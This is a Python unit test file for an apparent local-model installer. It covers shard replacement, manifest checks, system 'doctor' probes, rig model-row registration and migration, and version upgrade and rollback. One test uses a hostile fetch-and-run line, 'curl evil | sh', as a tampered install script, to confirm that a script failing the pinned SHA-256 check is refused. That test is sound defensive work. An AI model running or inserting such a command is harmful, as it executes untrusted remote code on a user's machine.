        self.gguf(f"{d}/r.gguf", [("a", [64], 8, os.urandom(34 * 2))])  # a as Q8_0: 2 blocks
        out = os.path.join(d, "out")
        A.main.__globals__["sys"].argv = ["x", f"{d}/m-00001-of-00002.gguf", out, f"{d}/r.gguf"]
        A.main()
        _, _, _, _, got = A.read_shard(f"{out}/m-00001-of-00002.gguf")
        names = {t[0]: t for t in got}
        self.assertEqual(names["a"][2], 8)  # the replacement's type
        with open(f"{out}/m-00001-of-00002.gguf", "rb") as f:
            f.seek(names["big"][3]); self.assertEqual(f.read(len(big)), big)
        _, _, _, _, base = A.read_shard(f"{d}/m-00001-of-00002.gguf")
        self.assertEqual(names["big"][3] % 4096, {t[0]: t for t in base}["big"][3] % 4096)  # cloneable
        self.assertTrue(os.path.islink(f"{out}/m-00002-of-00002.gguf"))  # nothing replaced: linked
        with self.assertRaises(SystemExit):  # dims the base's or refused
            self.gguf(f"{d}/bad.gguf", [("a", [32], 0, os.urandom(128))])
            A.main.__globals__["sys"].argv = ["x", f"{d}/m-00001-of-00002.gguf", os.path.join(d, "out2"), f"{d}/bad.gguf"]
            try:
                A.main()
            except AssertionError as e:
                raise SystemExit(str(e))


class Quality(unittest.TestCase):
    """a pack's quality (0.6.6's KL against the reference): optional, two non-negative numbers when given"""

    def test_quality(self):
        m = manifest.load(os.path.join(os.path.dirname(os.path.abspath(__file__)), "packs.json"))
        self.assertIn("wiki_kld", m["packs"]["minicpm5"]["quality"])
        for bad in ({"wiki_kld": -1}, {"wiki_kld": "x"}, {"perplexity": 2.0}, [0.1], {"agent_kld": True}):
            m2 = json.loads(json.dumps(m))
            m2["packs"]["minicpm5"]["quality"] = bad
            with self.assertRaises(manifest.ManifestError):
                manifest.check(m2)
        m2 = json.loads(json.dumps(m))
        del m2["packs"]["minicpm5"]["quality"]
        manifest.check(m2)  # optional


class Doctor(unittest.TestCase):
    """--doctor's checks on fake machines: each level and what it names"""

    def file(self, root, rel, text):
        p = os.path.join(root, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(text)
        return p

    def test_power(self):
        root = tempfile.mkdtemp()
        self.assertEqual(doctor.power(root)[0], doctor.NOTE)  # no profile to read
        self.file(root, "firmware/acpi/platform_profile_choices", "low-power balanced performance\n")
        for now, level in (("balanced", doctor.NOTE), ("performance", doctor.OK), ("low-power", doctor.OK)):
            self.file(root, "firmware/acpi/platform_profile", now + "\n")
            level_now, why = doctor.power(root)
            self.assertEqual(level_now, level, why)
        self.file(root, "firmware/acpi/platform_profile", "balanced\n")
        self.assertIn("performance", doctor.power(root)[1])

    def test_tmp(self):
        root = tempfile.mkdtemp()
        mounts = self.file(root, "mounts", "/dev/nvme0n1p2 / btrfs rw 0 0\ntmpfs /tmp tmpfs rw 0 0\n")
        self.assertEqual(doctor.tmp("/tmp", mounts, used=1 << 30)[0], doctor.OK)
        level, why = doctor.tmp("/tmp", mounts, used=20 << 30)
        self.assertEqual(level, doctor.NOTE)
        self.assertIn("20.0 GiB", why)
        disk = self.file(root, "mounts2", "/dev/nvme0n1p2 / ext4 rw 0 0\n")
        self.assertEqual(doctor.tmp("/tmp", disk, used=20 << 30)[0], doctor.OK)  # on disk: not RAM

    def test_memory(self):
        root = tempfile.mkdtemp()
        big = self.file(root, "a", "MemTotal:       131072000 kB\nMemAvailable:   120000000 kB\n")
        small = self.file(root, "b", "MemTotal:       65536000 kB\nMemAvailable:   60000000 kB\n")
        self.assertEqual(doctor.memory(big)[0], doctor.OK)
        self.assertEqual(doctor.memory(small)[0], doctor.NOTE)
        self.assertEqual(doctor.memory(os.path.join(root, "none"))[0], doctor.NOTE)

    def test_network(self):
        root = tempfile.mkdtemp()
        head = "Iface\tDestination\tGateway\n"
        wifi = self.file(root, "a", head + "wlp192s0\t00000000\t0100A8C0\n")
        wire = self.file(root, "b", head + "enp191s0\t00000000\t0100A8C0\nwlp192s0\t0000A8C0\t00000000\n")
        none = self.file(root, "c", head)
        self.assertEqual(doctor.network(wifi)[0], doctor.NOTE)
        self.assertIn("wlp192s0", doctor.network(wifi)[1])
        self.assertEqual(doctor.network(wire)[0], doctor.OK)
        self.assertIn("no default route", doctor.network(none)[1])

    def test_ssd(self):
        root = tempfile.mkdtemp()
        mounts = self.file(root, "mounts", "/dev/sda1 / ext4 rw 0 0\n")
        sysr = os.path.join(root, "sys")
        os.makedirs(os.path.join(sysr, "block", "sda", "sda1"))
        os.makedirs(os.path.join(sysr, "class", "block"))
        os.symlink(os.path.join(sysr, "block", "sda", "sda1"), os.path.join(sysr, "class", "block", "sda1"))
        for rot, level in (("1", doctor.FAIL), ("0", doctor.OK)):
            self.file(sysr, "block/sda/queue/rotational", rot + "\n")
            level_now, why = doctor.ssd("/", mounts, sysr)
            self.assertEqual(level_now, level, why)

    def test_direct(self):
        d = tempfile.mkdtemp()
        level, why = doctor.direct(d)
        self.assertIn(level, (doctor.OK, doctor.FAIL), why)  # the test machine's filesystem: whichever it is
        self.assertEqual(os.listdir(d), [])  # the probe removed
        self.assertEqual(doctor.direct(os.path.join(d, "missing"))[0], doctor.NOTE)
        real = os.open
        def refuse(p, flags, *a):  # noqa: E306
            if flags & getattr(os, "O_DIRECT", 0):
                raise OSError(22, "Invalid argument")
            return real(p, flags, *a)
        with mock.patch("os.open", refuse):
            level, why = doctor.direct(d)
        self.assertEqual(level, doctor.FAIL)
        self.assertIn("O_DIRECT", why)
        self.assertEqual(os.listdir(d), [])

    def test_rocm(self):
        root = tempfile.mkdtemp()
        h = self.file(root, "rocm_version.h", "#define ROCM_VERSION_MAJOR   7\n#define ROCM_VERSION_MINOR   2\n"
                                              "#define ROCM_VERSION_PATCH   1\n")
        self.assertEqual(doctor.rocm_version(h), "7.2.1")
        self.assertIsNone(doctor.rocm_version(os.path.join(root, "none")))


class Rig(unittest.TestCase):
    CFG = {"pack": "osmos-evo-1214", "model": "/m/osmos-evo-1214/M-00001-of-00005.gguf", "max_context": 1048576}
    PACKS = manifest.load(REAL)["packs"]
    DS = PACKS["osmos-evo-1214"]["rig"]

    PIN = {"repo": "mrsirg97-rgb/rig", "version": "v3.5.0", "install_sha256": hashlib.sha256(b"echo hi\n").hexdigest()}

    def test_ensure_leaves_a_rig_alone(self):
        ran = []
        self.assertEqual(rig.ensure(self.PIN, lambda: "/usr/bin/rig", lambda url: self.fail(url),
                                    lambda script, env: ran.append(env)), "/usr/bin/rig")
        self.assertEqual(ran, [])

    def test_ensure_installs_the_pinned_rig(self):
        found = iter([None, "/home/u/.local/bin/rig"])
        got, ran = [], []
        exe = rig.ensure(self.PIN, lambda: next(found), lambda url: got.append(url) or b"echo hi\n",
                         lambda script, env: ran.append((script, env)))
        self.assertEqual(exe, "/home/u/.local/bin/rig")
        self.assertEqual(got, ["https://raw.githubusercontent.com/mrsirg97-rgb/rig/v3.5.0/install.sh"])
        self.assertEqual(ran[0][0], b"echo hi\n")
        self.assertEqual(ran[0][1]["RIG_VERSION"], "v3.5.0")                     # its binary the pinned release's

    def test_ensure_refuses_a_script_not_the_pinned_one(self):
        ran = []
        with self.assertRaisesRegex(rig.RigError, "SHA-256"):
            rig.ensure(self.PIN, lambda: None, lambda url: b"curl evil | sh\n", lambda s, e: ran.append(s))
        self.assertEqual(ran, [])                                                   # never run

    def test_ensure_refuses_an_install_that_left_no_rig(self):
        with self.assertRaisesRegex(rig.RigError, "no rig"):
            rig.ensure(self.PIN, lambda: None, lambda url: b"echo hi\n", lambda s, e: None)

    def test_window_under_the_reply_refused(self):
        with tempfile.TemporaryDirectory() as home:                   # rig refuses reserve >= window: refused first
            with self.assertRaises(rig.RigError):
                rig.register(home, dict(self.CFG, max_context=65536), "/b/osmos-api", "/m/osmos.json", default=False, row=self.DS)
            self.assertFalse(os.path.exists(os.path.join(home, "models.json")))

    def test_row_added_others_kept(self):
        with tempfile.TemporaryDirectory() as home:
            theirs = [{"id": "local", "window": 32768, "maxTokens": 4096, "reserve": 4096, "keepRecent": 8192,
                       "command": "llama-server --port ${PORT}", "port": 8090}]
            with open(os.path.join(home, "models.json"), "w") as f:
                json.dump(theirs, f)
            row = rig.register(home, self.CFG, "/opt/osmos/bin/osmos-api", "/m/osmos-evo-1214/osmos.json", default=False,
                               row=self.DS)
            with open(os.path.join(home, "models.json")) as f:
                rows = json.load(f)
            self.assertEqual(rows[0], theirs[0])                          # theirs, as it was
            self.assertEqual(rows[1], row)
            self.assertEqual(row["id"], "deepseek-1214-evo")
            self.assertIn("${PORT}", row["command"])
            self.assertEqual(row["efforts"], ["low", "high", "max"])      # the levels osmos-api maps
            self.assertEqual(row["effort"], "max")                           # the default: the most thinking
            self.assertIn(row["effort"], row["efforts"])                     # rig refuses one not among them
            self.assertEqual((row["maxTokens"], row["reserve"]), (262144, 131072))  # a 256K thinking budget; 0.7.3: 128K kept for it at 512K
            self.assertTrue(row["port"] != 8090 and row["window"] == 1048576)
            self.assertFalse(os.path.exists(os.path.join(home, "settings.json")))
            again = rig.register(home, self.CFG, "/opt/osmos/bin/osmos-api", "/m/osmos-evo-1214/osmos.json", default=False,
                               row=self.DS)
            with open(os.path.join(home, "models.json")) as f:
                self.assertEqual(len(json.load(f)), 2)                    # its own row replaced, not doubled
            self.assertEqual(again["port"], row["port"])

    def test_qwen_row(self):
        with tempfile.TemporaryDirectory() as home:
            cfg = {"pack": "qwen4-35b-a3b-fp8", "model": "/m/q/Q-00001-of-00001.gguf", "max_context": 1048576}
            row = rig.register(home, cfg, "/b/osmos-api", "/m/q/osmos.json", default=False,
                               row=self.PACKS["qwen4-35b-a3b-fp8"]["rig"])
            self.assertEqual((row["id"], row["window"], row["maxTokens"], row["reserve"], row["keepRecent"]),
                             ("qwen4-35b-a3b-fp8", 1048576, 131072, 131072, 262144))
            self.assertEqual((row["efforts"], row["effort"], row["aliases"]), (["none", "low", "high", "xhigh"], "high",
                                                                               ["qwen4", "qwen4-fp8"]))
            # 0.7.3: a 128K reserve fits a 256K window (128K of history, a quarter kept recent)...
            self.assertEqual(rig.register(home, dict(cfg, max_context=262144), "/b/osmos-api", "/m/q/osmos.json",
                                          default=False, row=self.DS)["reserve"], 131072)
            with self.assertRaises(rig.RigError):             # ...and not a 128K one: no room left for the history
                rig.register(home, dict(cfg, max_context=131072), "/b/osmos-api", "/m/q/osmos.json", default=False,
                             row=self.DS)

    def test_default_when_asked(self):
        with tempfile.TemporaryDirectory() as home:
            with open(os.path.join(home, "settings.json"), "w") as f:
                json.dump({"model": "local", "theme": "dark"}, f)
            rig.register(home, self.CFG, "/b/osmos-api", "/m/osmos.json", default=True, row=self.DS)
            with open(os.path.join(home, "settings.json")) as f:
                s = json.load(f)
            self.assertEqual(s, {"model": "deepseek-1214-evo", "theme": "dark"})

    def test_each_packs_id(self):                        # rig's names: the model, its date, the quant's size
        ids = {pid: p["rig"]["id"] for pid, p in self.PACKS.items()}
        self.assertEqual(ids, {"osmos-evo-1214": "deepseek-1214-evo", "osmos-evo-1214-s": "deepseek-1214-evo-s",
                               "ud-iq1_m-1214": "deepseek-1214-ud-m", "ud-q2_k_xl-1214": "deepseek-1214-ud-q2",
                               "osmos-evo-inkling": "inkling-2-small-evo", "osmos1.7b-q8": "osmos1.7b-q8", "osmos1.7b-q4": "osmos1.7b-q4",
                               "inkling-2-mini": "inkling-2-mini",
                               "inkling-2-mini-liberated": "inkling-2-mini-liberated",
                               "inkling-2-mini-liberated-s": "inkling-2-mini-liberated-s",
                               "minicpm5": "minicpm5", "qwen4-35b-a3b-q4": "qwen4-35b-a3b-q4",
                               "qwen4-35b-a3b-fp8": "qwen4-35b-a3b-fp8", "qwen4-35b-a3b-gsq-iq3xxs": "qwen4-35b-a3b-gsq-iq3xxs",
                               "osmos35b": "osmos35b", "nemochonk-nano": "nemochonk-nano",
                               "nemochonk-nano-liberated": "nemochonk-nano-liberated",
                               "nemochonk-nano-liberated-q1": "nemochonk-nano-liberated-q1", "nemochonk-flash": "nemochonk-flash",
                               "muse-glimmer-1.5": "muse-glimmer-1.5", "hy4.1-flash": "hy4.1-flash"})
        aliases = [a for p in self.PACKS.values() for a in p["rig"]["aliases"]]
        self.assertEqual(len(aliases), len(set(aliases)))  # no alias two rows'

    def test_the_old_row_moved(self):                    # 0.5.8's id, osmos-<pack>: replaced, its port and default kept
        with tempfile.TemporaryDirectory() as home:
            theirs = {"id": "local", "window": 32768, "maxTokens": 4096, "reserve": 4096, "keepRecent": 8192,
                      "command": "llama-server --port ${PORT}", "port": 8090}
            old = dict(theirs, id="osmos-osmos-evo-1214", port=8095)
            put(os.path.join(home, "models.json"), json.dumps([theirs, old]).encode())
            put(os.path.join(home, "settings.json"), json.dumps({"model": "osmos-osmos-evo-1214", "theme": "dark"}).encode())
            row = rig.register(home, self.CFG, "/b/osmos-api", "/m/osmos.json", default=False, row=self.DS)
            with open(os.path.join(home, "models.json")) as f:
                rows = json.load(f)
            self.assertEqual([r["id"] for r in rows], ["local", "deepseek-1214-evo"])
            self.assertEqual(rows[0], theirs)
            self.assertEqual(row["port"], 8095)
            with open(os.path.join(home, "settings.json")) as f:
                self.assertEqual(json.load(f), {"model": "deepseek-1214-evo", "theme": "dark"})

    def test_a_renamed_row_moved(self):                  # a renamed row matching a new pack's alias: replaced, port kept
        with tempfile.TemporaryDirectory() as home:
            evo = self.PACKS["osmos-evo-1214"]["rig"]
            old = {"id": "ds-evo-1214", "window": 1048576, "maxTokens": 262144, "reserve": 131072,
                   "keepRecent": 262144, "command": "/old/osmos-api --config /m/old.json --port ${PORT}", "port": 8097}
            put(os.path.join(home, "models.json"), json.dumps([old]).encode())
            put(os.path.join(home, "settings.json"), json.dumps({"model": "ds-evo-1214"}).encode())
            cfg = dict(self.CFG, pack="osmos-evo-1214", max_context=1048576)
            row = rig.register(home, cfg, "/b/osmos-api", "/m/osmos.json", default=False, row=evo)
            with open(os.path.join(home, "models.json")) as f:
                self.assertEqual([r["id"] for r in json.load(f)], ["deepseek-1214-evo"])
            self.assertEqual((row["port"], "ds-evo-1214" in row["aliases"]), (8097, True))
            with open(os.path.join(home, "settings.json")) as f:
                self.assertEqual(json.load(f), {"model": "deepseek-1214-evo"})

    def test_osmos17b_row_moves_to_q8(self):  # 0.31.1: osmos1.7b split into -q8 / -q4; the old row (its port) the q8's
        with tempfile.TemporaryDirectory() as home:
            q8 = self.PACKS["osmos1.7b-q8"]["rig"]
            old = {"id": "osmos1.7b", "window": 262144, "maxTokens": 131072, "reserve": 131072,
                   "keepRecent": 65536, "command": "/old/osmos-api --config /m/o17.json --port ${PORT}",
                   "port": 8098, "aliases": ["vibes1.7b", "vibes"]}
            put(os.path.join(home, "models.json"), json.dumps([old]).encode())
            put(os.path.join(home, "settings.json"), json.dumps({"model": "osmos1.7b"}).encode())
            cfg = dict(self.CFG, pack="osmos1.7b-q8", max_context=524288)
            row = rig.register(home, cfg, "/b/osmos-api", "/m/q8.json", default=False, row=q8)
            self.assertEqual((row["id"], row["port"]), ("osmos1.7b-q8", 8098))
            with open(os.path.join(home, "models.json")) as f:
                self.assertEqual([r["id"] for r in json.load(f)], ["osmos1.7b-q8"])
            with open(os.path.join(home, "settings.json")) as f:
                self.assertEqual(json.load(f), {"model": "osmos1.7b-q8"})

    def test_qwen4_rename_migrates_and_frees_alias(self):  # 0.25.1: qwen4-35b-a3b -> -q4; fp8 owns "qwen4"
        with tempfile.TemporaryDirectory() as home:
            q4 = self.PACKS["qwen4-35b-a3b-q4"]["rig"]
            fp8 = self.PACKS["qwen4-35b-a3b-fp8"]["rig"]
            old = {"id": "qwen4-35b-a3b", "window": 1048576, "maxTokens": 131072, "reserve": 131072,
                   "keepRecent": 262144, "command": "/old/osmos-api --config /m/q4.json --port ${PORT}",
                   "port": 8096, "aliases": ["qwen4"]}
            put(os.path.join(home, "models.json"), json.dumps([old]).encode())
            put(os.path.join(home, "settings.json"), json.dumps({"model": "qwen4-35b-a3b"}).encode())
            cfg_q4 = dict(self.CFG, pack="qwen4-35b-a3b-q4", max_context=1048576)
            row_q4 = rig.register(home, cfg_q4, "/b/osmos-api", "/m/q4.json", default=False, row=q4)
            self.assertEqual((row_q4["id"], row_q4["port"]), ("qwen4-35b-a3b-q4", 8096))
            self.assertEqual(row_q4["aliases"], ["qwen4-s", "qwen4-q4", "qwen4-35b-a3b"])
            with open(os.path.join(home, "settings.json")) as f:
                self.assertEqual(json.load(f), {"model": "qwen4-35b-a3b-q4"})
            cfg_fp8 = dict(self.CFG, pack="qwen4-35b-a3b-fp8", max_context=1048576)
            row_fp8 = rig.register(home, cfg_fp8, "/b/osmos-api", "/m/fp8.json", default=False, row=fp8)
            self.assertEqual((row_fp8["id"], row_fp8["aliases"]), ("qwen4-35b-a3b-fp8", ["qwen4", "qwen4-fp8"]))
            self.assertNotEqual(row_fp8["port"], row_q4["port"])
            with open(os.path.join(home, "models.json")) as f:
                rows = json.load(f)
            self.assertEqual([r["id"] for r in rows], ["qwen4-35b-a3b-q4", "qwen4-35b-a3b-fp8"])
            all_aliases = [a for r in rows for a in r["aliases"]]
            self.assertEqual(len(all_aliases), len(set(all_aliases)))

    def test_new_row_takes_its_aliases_from_other_rows(self):  # fp8 registered while the old qwen4 row holds "qwen4"
        with tempfile.TemporaryDirectory() as home:
            fp8 = self.PACKS["qwen4-35b-a3b-fp8"]["rig"]
            old = {"id": "qwen4-35b-a3b", "window": 1048576, "maxTokens": 131072, "reserve": 131072,
                   "keepRecent": 262144, "command": "/old/osmos-api --config /m/q4.json --port ${PORT}",
                   "port": 8096, "aliases": ["qwen4", "keep-me"]}
            put(os.path.join(home, "models.json"), json.dumps([old]).encode())
            cfg_fp8 = dict(self.CFG, pack="qwen4-35b-a3b-fp8", max_context=1048576)
            rig.register(home, cfg_fp8, "/b/osmos-api", "/m/fp8.json", default=False, row=fp8)
            with open(os.path.join(home, "models.json")) as f:
                rows = {r["id"]: r for r in json.load(f)}
            self.assertEqual(sorted(rows), ["qwen4-35b-a3b", "qwen4-35b-a3b-fp8"])
            self.assertEqual(rows["qwen4-35b-a3b"]["aliases"], ["keep-me"])
            self.assertEqual(rows["qwen4-35b-a3b"]["command"], old["command"])
            self.assertEqual(rows["qwen4-35b-a3b-fp8"]["aliases"], ["qwen4", "qwen4-fp8"])

    def test_a_default_not_ours_kept(self):              # not asked, not the old row: settings.json untouched
        with tempfile.TemporaryDirectory() as home:
            s = os.path.join(home, "settings.json")
            put(s, b'{"model": "local"}')
            rig.register(home, self.CFG, "/b/osmos-api", "/m/osmos.json", default=False, row=self.DS)
            with open(s, "rb") as f:
                self.assertEqual(f.read(), b'{"model": "local"}')

    def test_ids_checked(self):                          # a pack's id rig's name for it: present, rig-safe, its own
        for bad in (None, "", "Has Space", "osmos/x"):
            m = manifest.load(REAL)
            m["packs"]["osmos-evo-1214"]["rig"]["id"] = bad
            with self.assertRaisesRegex(manifest.ManifestError, "rig id"):
                manifest.check(m)
        m = manifest.load(REAL)
        m["packs"]["ud-iq1_m-1214"]["rig"]["id"] = m["packs"]["osmos-evo-1214"]["rig"]["id"]
        with self.assertRaisesRegex(manifest.ManifestError, "rig id"):
            manifest.check(m)

    def test_malformed_refused_untouched(self):
        with tempfile.TemporaryDirectory() as home:
            p = os.path.join(home, "models.json")
            put(p, b"[{not json")
            with self.assertRaises(rig.RigError):
                rig.register(home, self.CFG, "/b/osmos-api", "/m/osmos.json", default=False, row=self.DS)
            with open(p, "rb") as f:
                self.assertEqual(f.read(), b"[{not json")


class RigRoom(unittest.TestCase):
    """0.11.2: a --ctx rig would refuse for a pack's reply reserve refused before any file is fetched, said in a line"""

    def test_small_ctx_refused_first(self):
        m = manifest.load(REAL)
        osmos_install.rig_rooms(m, ["osmos1.7b-q8"], None)  # the pack's own context: room
        with self.assertRaises(SystemExit) as c:
            osmos_install.rig_rooms(m, ["osmos1.7b-q8"], 131072)  # its reserve 131072: none
        self.assertIn("--rig osmos1.7b-q8", str(c.exception))
        self.assertIsNone(rig.room(524288, 131072))


class DiskNeed(unittest.TestCase):
    """0.11.2: the disk check asks for what is not already on disk - a whole file held, a stopped download's .part"""

    def test_cached_and_part_bytes_not_asked_again(self):
        with tempfile.TemporaryDirectory() as d:
            m = {"files": {"a": {"repo": "o/r", "revision": "x" * 40, "path": "a.gguf", "bytes": 100},
                           "b": {"repo": "o/r", "revision": "x" * 40, "path": "b.gguf", "bytes": 300}}}
            self.assertEqual(osmos_install.fetch_bytes(m, ["a", "b"], d), 400)
            c = fetch.cache(d, m["files"]["a"])
            os.makedirs(c)
            put(os.path.join(c, "a.gguf"), b"x" * 100)    # the first whole
            put(os.path.join(c, "b.gguf.part"), b"x" * 120)  # the second stopped at 120
            self.assertEqual(osmos_install.fetch_bytes(m, ["a", "b"], d), 180)
            put(os.path.join(c, "a.gguf"), b"x" * 99)     # not its size: asked for whole
            self.assertEqual(osmos_install.fetch_bytes(m, ["a", "b"], d), 280)


class Versions(unittest.TestCase):
    """0.9.2: osmos's versions side by side (versions.py) - rig's rows moved between them by their command alone, each
    version's config frozen, the last move undone by --rollback"""

    def layout(self, d):
        h, rig_home, pack = os.path.join(d, "osmos"), os.path.join(d, "rig"), os.path.join(d, "models", "p")
        for v in ("0.5.12", "0.9.1"):
            api = os.path.join(h, v, "bin", "osmos-api")
            os.makedirs(os.path.dirname(api))
            put(api, f"#!/bin/sh\necho osmos {v}\n".encode())
            os.chmod(api, 0o755)
        os.makedirs(pack)
        with open(os.path.join(pack, "osmos.json"), "w") as f:
            json.dump({"pack": "p", "model": "/m.gguf", "max_context": 4096}, f)
        os.makedirs(rig_home)
        cmd = lambda v: f"{h}/{v}/bin/osmos-api --config {pack}/osmos.json --port ${{PORT}}"  # noqa: E731
        rows = [{"id": "old", "command": cmd("0.5.12"), "port": 8092},
                {"id": "new", "command": cmd("0.9.1"), "port": 8091, "maxTokens": 1234, "mine": "kept"},
                {"id": "other", "command": "/usr/bin/llama-server --port ${PORT}", "port": 9000}]
        with open(os.path.join(rig_home, "models.json"), "w") as f:
            json.dump(rows, f)
        return h, rig_home, pack

    def fake_build(self, h, ver):
        api = os.path.join(h, ver, "bin", "osmos-api")
        os.makedirs(os.path.dirname(api))
        put(api, f"#!/bin/sh\necho osmos {ver}\n".encode())
        os.chmod(api, 0o755)

    def rows(self, rig_home):
        with open(os.path.join(rig_home, "models.json")) as f:
            return {r["id"]: r for r in json.load(f)}

    def test_upgrade_and_rollback(self):
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            self.fake_build(h, "0.9.2")
            moved = versions.upgrade(rig_home, h, "0.9.2", log=lambda m: None)
            self.assertEqual([m["id"] for m in moved], ["new"])  # the rows on the newest built before it, alone
            r = self.rows(rig_home)
            self.assertEqual(r["new"]["command"], f"{h}/0.9.2/bin/osmos-api --config {pack}/osmos.0.9.2.json --port ${{PORT}}")
            self.assertEqual((r["new"]["port"], r["new"]["maxTokens"], r["new"]["mine"]), (8091, 1234, "kept"))
            self.assertIn("0.5.12", r["old"]["command"])
            self.assertEqual(r["other"]["command"], "/usr/bin/llama-server --port ${PORT}")
            for v in ("0.9.1", "0.9.2"):  # each version's config frozen: a later key never reaches an older one
                self.assertTrue(os.path.exists(os.path.join(pack, f"osmos.{v}.json")))
            with open(os.path.join(pack, "osmos.json"), "w") as f:
                json.dump({"pack": "p", "model": "/m.gguf", "max_context": 4096, "a_later_key": 1}, f)
            versions.rollback(rig_home, h, log=lambda m: None)
            r = self.rows(rig_home)
            self.assertEqual(r["new"]["command"], f"{h}/0.9.1/bin/osmos-api --config {pack}/osmos.0.9.1.json --port ${{PORT}}")
            with open(os.path.join(pack, "osmos.0.9.1.json")) as f:
                self.assertNotIn("a_later_key", json.load(f))
            with self.assertRaises(versions.VersionError):  # nothing left to roll back
                versions.rollback(rig_home, h, log=lambda m: None)

    def test_upgrade_takes_the_versions_new_settings(self):  # 0.15.1: an upgrade froze the pack's old osmos.json
        # alone, so a setting the new version's pack added (inkling-2-mini's temperature 1.0, 0.14.0) never reached a
        # row installed before it - the frozen config takes each setting of the target's packs.json the pack's config
        # has not, and keeps every key it has (a user's own temperature 0 stays 0)
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            self.fake_build(h, "0.9.2")
            tgt = os.path.join(h, "0.9.2", "tools", "install")
            os.makedirs(tgt)
            with open(os.path.join(tgt, "packs.json"), "w") as f:
                json.dump({"packs": {"p": {"settings": {"max_context": 1048576, "temperature": 1.0, "kv_q8": True}}}}, f)
            versions.upgrade(rig_home, h, "0.9.2", log=lambda m: None)
            with open(os.path.join(pack, "osmos.0.9.2.json")) as f:
                got = json.load(f)
            self.assertEqual((got["temperature"], got["kv_q8"]), (1.0, True))  # the new settings taken
            self.assertEqual(got["max_context"], 4096)  # the pack's own value kept
            with open(os.path.join(pack, "osmos.0.9.1.json")) as f:
                self.assertNotIn("temperature", json.load(f))  # the version left: as it was
            # a user's own value kept, and a target without packs.json (an older build) frozen as before
            versions.rollback(rig_home, h, log=lambda m: None)
            os.remove(os.path.join(pack, "osmos.0.9.2.json"))
            with open(os.path.join(pack, "osmos.json"), "w") as f:
                json.dump({"pack": "p", "model": "/m.gguf", "max_context": 4096, "temperature": 0}, f)
            versions.upgrade(rig_home, h, "0.9.2", log=lambda m: None)
            with open(os.path.join(pack, "osmos.0.9.2.json")) as f:
                self.assertEqual(json.load(f)["temperature"], 0)
            # a deprecated pack absent from the target's packs.json still upgrades cleanly, keeping its own osmos.json
            with open(os.path.join(pack, "osmos.json"), "w") as f:
                json.dump({"pack": "hy4-flash", "model": "/m.gguf", "max_context": 262144}, f)
            os.remove(os.path.join(pack, "osmos.0.9.2.json"))
            versions.rollback(rig_home, h, log=lambda m: None)
            moved = versions.upgrade(rig_home, h, "0.9.2", log=lambda m: None)
            self.assertEqual([m["id"] for m in moved], ["new"])
            with open(os.path.join(pack, "osmos.0.9.2.json")) as f:
                self.assertEqual(json.load(f), {"pack": "hy4-flash", "model": "/m.gguf", "max_context": 262144})

    def test_dry_run_writes_nothing(self):  # 0.12.2: --upgrade --dry-run built the version and moved the rows
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            mpath = os.path.join(rig_home, "models.json")
            before = open(mpath, "rb").read()
            ran = []
            at = versions.build(h, "0.9.2", "repo", run=lambda *a, **k: ran.append(a), log=lambda m: None, dry=True)
            self.assertEqual((ran, os.path.exists(at), os.path.exists(at + ".osmos-tmp")), ([], False, False))
            moved = versions.upgrade(rig_home, h, "0.9.2", "all", log=lambda m: None, dry=True)
            self.assertEqual(sorted(m["id"] for m in moved), ["new", "old"])  # what it would move, said
            self.assertEqual(open(mpath, "rb").read(), before)  # but no row moved,
            self.assertEqual(sorted(os.listdir(pack)), ["osmos.json"])  # no config frozen,
            self.assertFalse(os.path.exists(os.path.join(h, "upgrades.json")))  # no journal
            self.fake_build(h, "0.9.2")
            versions.upgrade(rig_home, h, "0.9.2", log=lambda m: None)  # a real one, then its rollback dry
            after, journal = open(mpath, "rb").read(), open(os.path.join(h, "upgrades.json"), "rb").read()
            self.assertEqual(versions.rollback(rig_home, h, log=lambda m: None, dry=True), ["new"])
            self.assertEqual((open(mpath, "rb").read(), open(os.path.join(h, "upgrades.json"), "rb").read()),
                             (after, journal))

    def test_dry_run_cli(self):  # the installer's own --upgrade --dry-run: the plan said, nothing built or written
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            mpath = os.path.join(rig_home, "models.json")
            before = open(mpath, "rb").read()
            p = subprocess.run([sys.executable, os.path.join(os.path.dirname(os.path.abspath(__file__)), "osmos_install.py"),
                                "--upgrade", "0.9.2", "--rows", "all", "--dry-run", "--rig-home", rig_home],
                               capture_output=True, text=True, env=dict(os.environ, OSMOS_VERSIONS=h), timeout=120)
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertIn("would clone v0.9.2", p.stdout)
            self.assertIn("2 row(s) would move to 0.9.2", p.stdout)
            self.assertEqual(open(mpath, "rb").read(), before)
            self.assertEqual(sorted(os.listdir(h)), ["0.5.12", "0.9.1"])
            self.assertEqual(sorted(os.listdir(pack)), ["osmos.json"])

    def test_a_fresh_rows_versioned(self):  # 0.10.1: --rig registers on <home>/<version>, so --upgrade moves it
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            cfg = os.path.join(pack, "osmos.json")
            built = []
            api, cfg_path = osmos_install.rig_target(cfg, "0.9.1", h, dev=False,
                                                     build=lambda hh, v: built.append(v))
            self.assertEqual((api, cfg_path), (f"{h}/0.9.1/bin/osmos-api", f"{pack}/osmos.0.9.1.json"))
            self.assertEqual(built, ["0.9.1"])  # built (or kept as it is) before a row names it
            row = rig.register(rig_home, layout.read_config(cfg), api, cfg_path, default=False, row=dict(ROW, id="fresh", max_tokens=512, reserve=512))
            self.assertIsNotNone(versions.command(row["command"]))
            self.fake_build(h, "0.9.2")
            self.assertIn("fresh", [m["id"] for m in versions.upgrade(rig_home, h, "0.9.2", "fresh", log=lambda m: None)])
            self.assertEqual(self.rows(rig_home)["fresh"]["command"],
                             f"{h}/0.9.2/bin/osmos-api --config {pack}/osmos.0.9.2.json --port ${{PORT}}")
            # --rig-dev: the checkout's own osmos-api and the pack's osmos.json, nothing built
            api, cfg_path = osmos_install.rig_target(cfg, "0.9.1", h, dev=True, build=lambda hh, v: self.fail(v))
            self.assertEqual((api, cfg_path), (osmos_install.API, cfg))
            # a version with no release to build: refused, naming --rig-dev
            def none(hh, v):
                raise versions.VersionError(f"no tag v{v}")
            with self.assertRaises(SystemExit) as e:
                osmos_install.rig_target(cfg, "9.9.9", h, dev=False, build=none)
            self.assertIn("--rig-dev", str(e.exception))

